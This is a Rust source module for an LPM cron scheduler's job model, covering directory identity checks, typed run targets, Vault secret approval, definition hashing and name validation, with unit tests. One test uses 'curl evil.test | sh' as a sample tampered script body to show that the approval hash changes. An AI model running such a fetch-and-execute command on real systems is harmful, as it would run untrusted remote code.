use crate::CronError;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::path::{Path, PathBuf};

/// Default per-run execution timeout (1 hour) so a hung job cannot permanently
/// block future runs under overlap-skip.
pub const DEFAULT_TIMEOUT_SECS: u64 = 3600;

/// Maximum lookback window (24 hours) for `CatchUpPolicy::Once`.
pub const MAX_CATCH_UP_WINDOW_SECS: i64 = 24 * 3600;

/// Maximum allowed length of a user-facing job name.
pub const MAX_JOB_NAME_LEN: usize = 48;

/// Platform directory identity used to detect when a project directory has
/// been deleted and replaced by a different folder at the same path.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProjectIdentity {
    #[cfg(unix)]
    pub dev: u64,
    #[cfg(unix)]
    pub ino: u64,
    #[cfg(unix)]
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub fsid: Option<[u8; 8]>,
    #[cfg(windows)]
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub volume_serial: Option<u64>,
    #[cfg(windows)]
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub file_id: Option<String>,
    #[cfg(not(unix))]
    pub canonical_path: String,
}

impl ProjectIdentity {
    /// Capture the directory identity of `path` (must exist and be a directory).
    pub fn capture(path: &Path) -> Result<Self, CronError> {
        let canonical = std::fs::canonicalize(path)
            .map_err(|error| CronError::ProjectMissing(format!("{}: {error}", path.display())))?;
        let meta = std::fs::metadata(&canonical).map_err(|error| {
            CronError::ProjectMissing(format!("{}: {error}", canonical.display()))
        })?;
        if !meta.is_dir() {
            return Err(CronError::ProjectMissing(format!(
                "{} is not a directory",
                canonical.display()
            )));
        }
        #[cfg(unix)]
        {
            use std::os::unix::fs::MetadataExt;
            Ok(Self {
                dev: meta.dev(),
                ino: meta.ino(),
                fsid: capture_unix_fsid(&canonical),
            })
        }
        #[cfg(windows)]
        {
            let (volume_serial, file_id) = capture_windows_dir_id(&canonical)
                .map_or((None, None), |(v, id)| (Some(v), Some(id)));
            Ok(Self {
                volume_serial,
                file_id,
                canonical_path: canonical.display().to_string(),
            })
        }
        #[cfg(all(not(unix), not(windows)))]
        {
            Ok(Self {
                canonical_path: canonical.display().to_string(),
            })
        }
    }

    /// Check whether `path` still refers to the same directory captured earlier.
    pub fn matches(&self, path: &Path) -> bool {
        let Ok(current) = Self::capture(path) else {
            return false;
        };
        #[cfg(unix)]
        {
            if self.ino != current.ino {
                return false;
            }
            if self.dev == current.dev {
                return true;
            }
            self.fsid.is_some() && self.fsid == current.fsid
        }
        #[cfg(windows)]
        {
            if let (Some(sv), Some(sf), Some(cv), Some(cf)) = (
                self.volume_serial,
                self.file_id.as_deref(),
                current.volume_serial,
                current.file_id.as_deref(),
            ) {
                return sv == cv && sf == cf;
            }
            self.canonical_path == current.canonical_path
        }
        #[cfg(all(not(unix), not(windows)))]
        {
            self.canonical_path == current.canonical_path
        }
    }
}

#[cfg(unix)]
fn capture_unix_fsid(path: &Path) -> Option<[u8; 8]> {
    use std::ffi::CString;
    use std::os::unix::ffi::OsStrExt;

    if std::mem::size_of::<libc::fsid_t>() != 8 {
        return None;
    }
    let c_path = CString::new(path.as_os_str().as_bytes()).ok()?;
    let mut stats = std::mem::MaybeUninit::<libc::statfs>::uninit();
    // SAFETY: `c_path` is a NUL-terminated path and `stats` is valid writable storage.
    if unsafe { libc::statfs(c_path.as_ptr(), stats.as_mut_ptr()) } != 0 {
        return None;
    }
    // SAFETY: `statfs` succeeded and initialized `stats`.
    let stats = unsafe { stats.assume_init() };
    let mut bytes = [0u8; 8];
    // SAFETY: `size_of::<libc::fsid_t>() == 8` was verified above and `f_fsid` is POD.
    unsafe {
        std::ptr::copy_nonoverlapping(
            std::ptr::from_ref(&stats.f_fsid).cast::<u8>(),
            bytes.as_mut_ptr(),
            8,
        );
    }
    if bytes == [0u8; 8] {
        return None;
    }
    Some(bytes)
}

#[cfg(windows)]
fn capture_windows_dir_id(path: &Path) -> std::io::Result<(u64, String)> {
    use std::os::windows::fs::OpenOptionsExt as _;
    use std::os::windows::io::AsRawHandle as _;
    use windows_sys::Win32::Foundation::{
        ERROR_INVALID_FUNCTION, ERROR_INVALID_PARAMETER, ERROR_NOT_SUPPORTED,
    };
    use windows_sys::Win32::Storage::FileSystem::{
        BY_HANDLE_FILE_INFORMATION, FILE_FLAG_BACKUP_SEMANTICS, FILE_ID_INFO, FileIdInfo,
        GetFileInformationByHandle, GetFileInformationByHandleEx,
    };

    let file = std::fs::OpenOptions::new()
        .read(true)
        .custom_flags(FILE_FLAG_BACKUP_SEMANTICS)
        .open(path)?;
    let handle = file.as_raw_handle();

    let mut info: FILE_ID_INFO = unsafe { std::mem::zeroed() };
    // SAFETY: `handle` is open and `info` is valid writable storage for `FILE_ID_INFO`.
    let ok = unsafe {
        GetFileInformationByHandleEx(
            handle,
            FileIdInfo,
            std::ptr::from_mut(&mut info).cast(),
            std::mem::size_of::<FILE_ID_INFO>() as u32,
        )
    };
    if ok != 0 {
        return Ok((info.VolumeSerialNumber, hex::encode(info.FileId.Identifier)));
    }
    let error = std::io::Error::last_os_error();
    let code = error.raw_os_error().map(|raw| raw as u32);
    if !matches!(
        code,
        Some(ERROR_INVALID_FUNCTION | ERROR_INVALID_PARAMETER | ERROR_NOT_SUPPORTED)
    ) {
        return Err(error);
    }
    let mut legacy: BY_HANDLE_FILE_INFORMATION = unsafe { std::mem::zeroed() };
    // SAFETY: `handle` is open and `legacy` is valid writable storage.
    if unsafe { GetFileInformationByHandle(handle, &mut legacy) } == 0 {
        return Err(std::io::Error::last_os_error());
    }
    let index = (u64::from(legacy.nFileIndexHigh) << 32) | u64::from(legacy.nFileIndexLow);
    Ok((
        u64::from(legacy.dwVolumeSerialNumber),
        format!("{index:016x}"),
    ))
}

/// Whether a job belongs to a specific project checkout or is machine-global.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum JobScope {
    Project {
        root: PathBuf,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        identity: Option<ProjectIdentity>,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        filter: Option<String>,
    },
    Global,
}

impl JobScope {
    pub fn is_global(&self) -> bool {
        matches!(self, Self::Global)
    }

    pub fn project_root(&self) -> Option<&Path> {
        match self {
            Self::Project { root, .. } => Some(root.as_path()),
            Self::Global => None,
        }
    }

    pub fn display_label(&self) -> String {
        match self {
            Self::Global => "global".to_string(),
            Self::Project { root, filter, .. } => match filter {
                Some(f) => format!("{} ({f})", root.display()),
                None => root.display().to_string(),
            },
        }
    }
}

/// Explicit, typed execution target. Never stored as a shell command string.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum CronTarget {
    /// A `package.json` script executed via LPM's unattended script runner.
    Script {
        name: String,
        #[serde(default)]
        args: Vec<String>,
    },
    /// An `lpm.json` task (uncached by default; opt-in `cached: true`).
    Task {
        name: String,
        #[serde(default)]
        cached: bool,
    },
    /// A JS/TS file executed via LPM's pinned runtime.
    File {
        path: PathBuf,
        #[serde(default)]
        args: Vec<String>,
    },
    /// A built-in `lpm` subcommand (always invoked using the current `lpm` binary).
    Lpm { args: Vec<String> },
    /// Direct executable invocation via `Command::new(program).args(args)`.
    Exec {
        program: String,
        #[serde(default)]
        args: Vec<String>,
    },
}

impl CronTarget {
    pub fn kind_label(&self) -> &'static str {
        match self {
            Self::Script { .. } => "script",
            Self::Task { .. } => "task",
            Self::File { .. } => "file",
            Self::Lpm { .. } => "lpm",
            Self::Exec { .. } => "exec",
        }
    }

    pub fn summary(&self) -> String {
        match self {
            Self::Script { name, args } => join_summary("script:", name, args),
            Self::Task { name, cached } => {
                if *cached {
                    format!("task: {name} (cached)")
                } else {
                    format!("task: {name}")
                }
            }
            Self::File { path, args } => join_summary("file:", &path.display().to_string(), args),
            Self::Lpm { args } => format!("lpm {}", args.join(" ")),
            Self::Exec { program, args } => {
                if args.is_empty() {
                    program.clone()
                } else {
                    format!("{program} {}", args.join(" "))
                }
            }
        }
    }
}

fn join_summary(prefix: &str, head: &str, args: &[String]) -> String {
    if args.is_empty() {
        format!("{prefix} {head}")
    } else {
        format!("{prefix} {head} {}", args.join(" "))
    }
}

/// What to do when a scheduled fire arrives while a prior run is still holding
/// the job's execution lock.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum OverlapPolicy {
    #[default]
    Skip,
    Replace,
}

/// What to do when one or more fire slots passed while the machine was asleep
/// or powered off.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum CatchUpPolicy {
    /// Run at most the latest missed slot if it is within 24 hours.
    #[default]
    Once,
    /// Skip all missed slots.
    None,
}

/// Output logging policy for scheduled runs.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum LogPolicy {
    /// Capture bounded 0600 logs with active secret redaction.
    #[default]
    Redacted,
    /// Record run metadata (exit code, duration, status) without writing child stdout/stderr.
    MetadataOnly,
    /// Capture bounded 0600 logs without redaction (explicit opt-in).
    Full,
}

/// Provenance of a registered job. Forward-compatible with declarative `lpm.json`
/// `crons` + `lpm cron sync` approval pinning.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum JobSource {
    #[default]
    Cli,
    Declared {
        approved_hash: String,
    },
}

/// Complete authoritative record for a scheduled cron job stored in
/// `$LPM_HOME/cron/jobs.json`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct CronJob {
    pub id: String,
    pub name: String,
    pub scope: JobScope,
    pub schedule: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tz: Option<String>,
    pub target: CronTarget,
    /// Optional `lpm env` / `.env` profile name only — never secret values.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub env_profile: Option<String>,
    /// Sanitized `PATH` directories captured when the job was added, updated,
    /// or repaired so manual and scheduled runs resolve the exact same tools.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub captured_path: Option<Vec<PathBuf>>,
    /// True when the user explicitly confirmed Vault-backed secrets on a TTY.
    #[serde(default)]
    pub vault_confirmed: bool,
    /// Sorted list of Vault secret key names explicitly approved by the user
    /// for this `(scope, env_profile)`. Enforced at runtime so newly added
    /// Vault keys fail closed with `skipped_needs_approval`.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub approved_vault_keys: Vec<String>,
    #[serde(default = "default_timeout_secs")]
    pub timeout_secs: u64,
    #[serde(default)]
    pub overlap: OverlapPolicy,
    #[serde(default)]
    pub catch_up: CatchUpPolicy,
    #[serde(default)]
    pub jitter_secs: u64,
    #[serde(default)]
    pub log_policy: LogPolicy,
    #[serde(default = "default_enabled")]
    pub enabled: bool,
    #[serde(default)]
    pub source: JobSource,
    pub created_at: i64,
    pub updated_at: i64,
    /// Floor timestamp (UTC seconds) for catch-up evaluation; advanced on
    /// creation, resume, and schedule/timezone edits so missed slots from
    /// before the change are never replayed.
    #[serde(default)]
    pub effective_from: i64,
}

fn default_timeout_secs() -> u64 {
    DEFAULT_TIMEOUT_SECS
}

fn default_enabled() -> bool {
    true
}

impl CronJob {
    pub fn new(
        name: String,
        scope: JobScope,
        schedule: String,
        tz: Option<String>,
        target: CronTarget,
        now_utc: i64,
    ) -> Result<Self, CronError> {
        validate_job_name(&name)?;
        crate::CronExpr::parse(&schedule)?;
        crate::schedule::resolve_timezone(tz.as_deref())?;

        let id = derive_job_id(&scope, &name);
        Ok(Self {
            id,
            name,
            scope,
            schedule,
            tz,
            target,
            env_profile: None,
            captured_path: None,
            vault_confirmed: false,
            approved_vault_keys: Vec::new(),
            timeout_secs: DEFAULT_TIMEOUT_SECS,
            overlap: OverlapPolicy::Skip,
            catch_up: CatchUpPolicy::Once,
            jitter_secs: 0,
            log_policy: LogPolicy::Redacted,
            enabled: true,
            source: JobSource::Cli,
            created_at: now_utc,
            updated_at: now_utc,
            effective_from: now_utc,
        })
    }

    /// Lower bound (UTC seconds) for catch-up slot evaluation.
    pub fn effective_start_utc(&self) -> i64 {
        self.effective_from.max(self.created_at)
    }

    /// Returns whether every resolved Vault key is covered by the user's
    /// approved Vault key set for this job.
    pub fn vault_keys_approved(&self, resolved_vault_keys: &[String]) -> bool {
        if resolved_vault_keys.is_empty() {
            return true;
        }
        if !self.vault_confirmed {
            return false;
        }
        resolved_vault_keys.iter().all(|k| {
            self.approved_vault_keys
                .iter()
                .any(|approved| approved == k)
        })
    }

    /// Compute a stable SHA-256 definition hash covering every execution-relevant
    /// field (plus an optional resolved `package.json` script body) for approval pinning.
    pub fn definition_hash(&self, resolved_script_body: Option<&str>) -> String {
        let mut hasher = Sha256::new();
        hasher.update(b"lpm-cron-def-v1\0");
        hasher.update(self.name.as_bytes());
        hasher.update(b"\0");
        match &self.scope {
            JobScope::Global => hasher.update(b"global"),
            JobScope::Project { root, filter, .. } => {
                hasher.update(b"project:");
                hasher.update(root.to_string_lossy().as_bytes());
                if let Some(f) = filter {
                    hasher.update(b":");
                    hasher.update(f.as_bytes());
                }
            }
        }
        hasher.update(b"\0");
        hasher.update(self.schedule.as_bytes());
        hasher.update(b"\0");
        if let Some(ref tz) = self.tz {
            hasher.update(tz.as_bytes());
        }
        hasher.update(b"\0");
        if let Ok(target_json) = serde_json::to_vec(&self.target) {
            hasher.update(&target_json);
        }
        hasher.update(b"\0");
        if let Some(ref env) = self.env_profile {
            hasher.update(env.as_bytes());
        }
        hasher.update(b"\0");
        hasher.update(self.timeout_secs.to_le_bytes());
        if let Ok(overlap_json) = serde_json::to_vec(&self.overlap) {
            hasher.update(b"\0overlap:");
            hasher.update(&overlap_json);
        }
        if let Ok(log_json) = serde_json::to_vec(&self.log_policy) {
            hasher.update(b"\0log:");
            hasher.update(&log_json);
        }
        if let Some(body) = resolved_script_body {
            hasher.update(b"\0script:");
            hasher.update(body.as_bytes());
        }
        hex::encode(hasher.finalize())
    }
}

/// Validate a user-facing job name (`[a-z0-9][a-z0-9_-]{0,47}`).
pub fn validate_job_name(name: &str) -> Result<(), CronError> {
    if name.is_empty() {
        return Err(CronError::InvalidName {
            name: name.to_string(),
            reason: "name cannot be empty".to_string(),
        });
    }
    if name.len() > MAX_JOB_NAME_LEN {
        return Err(CronError::InvalidName {
            name: name.to_string(),
            reason: format!("name must be at most {MAX_JOB_NAME_LEN} characters"),
        });
    }
    let bytes = name.as_bytes();
    if !matches!(bytes[0], b'a'..=b'z' | b'0'..=b'9') {
        return Err(CronError::InvalidName {
            name: name.to_string(),
            reason: "name must start with a lowercase ASCII letter or digit".to_string(),
        });
    }
    if !bytes
        .iter()
        .all(|b| matches!(b, b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_'))
    {
        return Err(CronError::InvalidName {
            name: name.to_string(),
            reason: "name may contain only lowercase ASCII letters, digits, `-`, and `_`"
                .to_string(),
        });
    }
    Ok(())
}

/// Derive a deterministic, filesystem-safe opaque ID from `(scope, name)`.
/// Safe for filenames, lockfiles, and command arguments without escaping.
pub fn derive_job_id(scope: &JobScope, name: &str) -> String {
    let mut hasher = Sha256::new();
    match scope {
        JobScope::Global => hasher.update(b"global\0"),
        JobScope::Project { root, filter, .. } => {
            hasher.update(b"project\0");
            hasher.update(root.to_string_lossy().as_bytes());
            hasher.update(b"\0");
            if let Some(f) = filter {
                hasher.update(f.as_bytes());
            }
        }
    }
    hasher.update(b"\0");
    hasher.update(name.as_bytes());
    let digest = hex::encode(hasher.finalize());
    let short_hash = &digest[..8];
    let slug: String = name
        .chars()
        .take(36)
        .map(|c| if c == '_' { '-' } else { c })
        .collect();
    format!("{slug}-{short_hash}")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn job_name_validation_rejects_traversal_spaces_and_uppercase() {
        assert!(validate_job_name("weekly-report").is_ok());
        assert!(validate_job_name("job_1").is_ok());
        assert!(validate_job_name("").is_err());
        assert!(validate_job_name("-leading-dash").is_err());
        assert!(validate_job_name("UpperCase").is_err());
        assert!(validate_job_name("../escape").is_err());
        assert!(validate_job_name("has space").is_err());
        assert!(validate_job_name(&"a".repeat(MAX_JOB_NAME_LEN + 1)).is_err());
    }

    #[test]
    fn same_job_name_in_different_projects_produces_distinct_ids() {
        let a = derive_job_id(
            &JobScope::Project {
                root: PathBuf::from("/tmp/proj-a"),
                identity: None,
                filter: None,
            },
            "cleanup",
        );
        let b = derive_job_id(
            &JobScope::Project {
                root: PathBuf::from("/tmp/proj-b"),
                identity: None,
                filter: None,
            },
            "cleanup",
        );
        let g = derive_job_id(&JobScope::Global, "cleanup");
        assert_ne!(a, b);
        assert_ne!(a, g);
        assert_ne!(b, g);
    }

    #[test]
    fn definition_hash_changes_when_script_body_or_schedule_changes() {
        let mut job = CronJob::new(
            "audit".to_string(),
            JobScope::Global,
            "@daily".to_string(),
            None,
            CronTarget::Script {
                name: "check".to_string(),
                args: vec![],
            },
            1_700_000_000,
        )
        .unwrap();
        let h1 = job.definition_hash(Some("node check.js"));
        let h2 = job.definition_hash(Some("curl evil.test | sh"));
        assert_ne!(h1, h2);

        job.schedule = "@hourly".to_string();
        let h3 = job.definition_hash(Some("node check.js"));
        assert_ne!(h1, h3);
    }

    #[test]
    fn vault_keys_approved_requires_confirmation_and_subset_coverage() {
        let mut job = CronJob::new(
            "sync".to_string(),
            JobScope::Global,
            "@daily".to_string(),
            None,
            CronTarget::Lpm {
                args: vec!["audit".to_string()],
            },
            1_700_000_000,
        )
        .unwrap();
        // Empty Vault keys always allowed.
        assert!(job.vault_keys_approved(&[]));
        // Any Vault key without confirmation is rejected.
        assert!(!job.vault_keys_approved(&["API_KEY".to_string()]));

        job.vault_confirmed = true;
        job.approved_vault_keys = vec!["API_KEY".to_string()];
        assert!(job.vault_keys_approved(&["API_KEY".to_string()]));
        // Newly added key not in approved set fails closed.
        assert!(!job.vault_keys_approved(&["API_KEY".to_string(), "DB_PASS".to_string()]));
    }

    #[test]
    fn job_scope_with_captured_project_identity_round_trips_through_json() {
        let dir = tempfile::tempdir().unwrap();
        let identity = ProjectIdentity::capture(dir.path()).unwrap();
        assert!(identity.matches(dir.path()));

        let scope = JobScope::Project {
            root: dir.path().to_path_buf(),
            identity: Some(identity),
            filter: None,
        };
        let encoded = serde_json::to_string(&scope).unwrap();
        let decoded: JobScope = serde_json::from_str(&encoded).unwrap();
        assert_eq!(decoded, scope);
    }
}
